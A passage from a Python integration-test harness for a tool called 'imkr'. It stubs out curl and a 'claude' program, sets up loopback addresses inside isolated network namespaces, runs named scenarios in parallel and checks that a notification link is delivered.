        w = world(new, name, listen, f'remote = true\nremote_listen = "{listen}:4657"\n'
                  '[push]\nwebhook = "http://127.0.0.1:9/hook"\n')
        told = f"{w['home']}/told"
        with open(f"{w['home']}/bin/curl", "w") as f:
            f.write(f"#!/bin/sh\ncat >> {told}\n")
        with open(f"{w['home']}/bin/claude", "w") as f:
            f.write("#!/bin/sh\nsleep 3\necho '{}' | imkr status working\nsleep 2\n"
                    "echo '{}' | imkr status blocked\nsleep 100\n")
        os.chmod(f"{w['home']}/bin/claude", 0o755)
        serve_remote(w)
        imkr(w, "new", "--", f"{w['home']}/bin/claude")
        until("a notification", lambda told=told: os.path.exists(told) and "blocked" in open(told).read())
        found = re.search(r'link\\*"\s*:\s*\\*"([^"\\]*)', open(told).read())
        found = found[1] if found else ""
        check(found == wanted, f"listening on {listen}: {found!r}")


SCENARIOS = {f.__name__: f for f in (machines, between, second, contacts, guesses, tries, page,
                                     port, typed, register, names, silent, escapes, late, link,
                                     older)}


def inside(name, new, old):
    global BASE
    BASE = tempfile.mkdtemp(prefix="imkr-encrypted-")
    try:
        subprocess.run(["ip", "link", "set", "lo", "up"], check=True)
        for ip in (A, B, M, LAN, "192.168.77.2"):
            subprocess.run(["ip", "addr", "add", ip + "/32", "dev", "lo"], check=True)
        SCENARIOS[name](new, old)
    finally:
        for p in PROCS:
            if p.poll() is None:
                p.kill()
        stop_servers()
        for path in [BASE, *RUNTIMES]:
            shutil.rmtree(path, ignore_errors=True)
    sys.exit(check.failed != 0)


def stop_servers():
    """Ends what still runs in this scenario's worlds, by PID."""
    for pid in filter(str.isdigit, os.listdir("/proc")):
        try:
            if f"HOME={BASE}/".encode() in open(f"/proc/{pid}/environ", "rb").read():
                os.kill(int(pid), signal.SIGTERM)
        except OSError:
            pass
    time.sleep(1)


def main():
    args = sys.argv[1:]
    old = ""
    if "--old" in args:
        at = args.index("--old")
        old = os.path.abspath(args[at + 1])
        del args[at:at + 2]
    new = os.path.abspath(args[0] if args else os.path.join(HERE, "../target/debug/imkr"))
    running = {
        name: subprocess.Popen(
            ["unshare", "-cn", "--keep-caps", sys.executable, "-u", __file__, "--inside", name, new, old],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        for name in SCENARIOS
    }
    failed = []
    for name, p in running.items():
        said = p.communicate(timeout=240)[0]
        print(f"== {name}: {SCENARIOS[name].__doc__.strip()}\n{said}", end="")
        if p.returncode:
            failed.append(name)
    print(f"FAILED: {', '.join(failed)}" if failed else "all passed")
    sys.exit(bool(failed))


if __name__ == "__main__":
    if sys.argv[1:2] == ["--inside"]:
        inside(*sys.argv[2:5])
    main()
